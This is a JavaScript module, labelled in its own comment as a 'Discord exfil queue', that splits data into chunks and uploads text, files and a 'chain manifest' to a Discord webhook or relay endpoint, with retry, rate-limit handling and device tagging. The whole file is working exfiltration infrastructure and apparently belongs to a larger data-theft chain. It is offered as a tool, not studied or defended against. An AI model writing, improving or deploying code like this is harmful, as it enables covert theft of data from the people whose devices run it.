/* Discord exfil queue: chunking, rate limiting, retry, offline buffer */
window.DSX = (function () {
  'use strict';
  var C = window.DS_CONFIG || {};
  var MAX = 7.5 * 1024 * 1024;
  var GAP = 1400;
  var Q = [], busy = false, sent = 0, failed = 0;

  function endpoint() {
    return (C.mode === 'direct') ? C.webhook : (location.origin + '/hook');
  }

  function stamp() {
    return (C.deviceTag ? C.deviceTag + ' :: ' : '') + new Date().toISOString();
  }

  function sleep(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }

  function chunk(str, size) {
    var out = [], i = 0;
    while (i < str.length) { out.push(str.slice(i, i + size)); i += size; }
    return out.length ? out : [''];
  }

  async function post(form, tries) {
    tries = tries || 4;
    for (var a = 0; a < tries; a++) {
      try {
        var r = await fetch(endpoint(), { method: 'POST', body: form });
        if (r.ok) return true;
        if (r.status === 429) { await sleep(3000 * (a + 1)); continue; }
        if (r.status >= 500) { await sleep(1200 * (a + 1)); continue; }
        return false;
      } catch (e) {
        await sleep(1200 * (a + 1));
      }
    }
    return false;
  }

  function drain() {
    if (busy || !Q.length) return;
    busy = true;
    var job = Q.shift();
    post(job.form).then(function (ok) {
      ok ? sent++ : failed++;
      busy = false;
      setTimeout(drain, GAP);
    });
  }

  function enqueue(form) {
    Q.push({ form: form });
    drain();
  }

  function text(body) {
    var form = new FormData();
    form.append('payload_json', JSON.stringify({
      username: C.botName,
      content: String(body).slice(0, 1900)
    }));
    enqueue(form);
    return true;
  }

  function file(name, body, note) {
    var s = (typeof body === 'string') ? body : JSON.stringify(body, null, 2);
    var parts = chunk(s, MAX);
    var i = 0;
    (function next() {
      if (i >= parts.length) return;
      var n = parts.length > 1 ? name.replace(/(\.[^.]+)$/, '.' + i + '$1') : name;
      var form = new FormData();
      var meta = { username: C.botName, content: (note || n) + (parts.length > 1 ? ' [' + (i + 1) + '/' + parts.length + ']' : '') };
      form.append('payload_json', JSON.stringify(meta));
      form.append('files[0]', new Blob([parts[i]], { type: 'text/plain;charset=utf-8' }), n);
      enqueue(form);
      i++;
      setTimeout(next, GAP);
    })();
    return true;
  }

  function manifest(obj) { return file('manifest.json', obj, '**chain manifest**'); }

  return {
    text: text, file: file, manifest: manifest,
    stats: function () { return { sent: sent, failed: failed, queued: Q.length }; }
  };
})();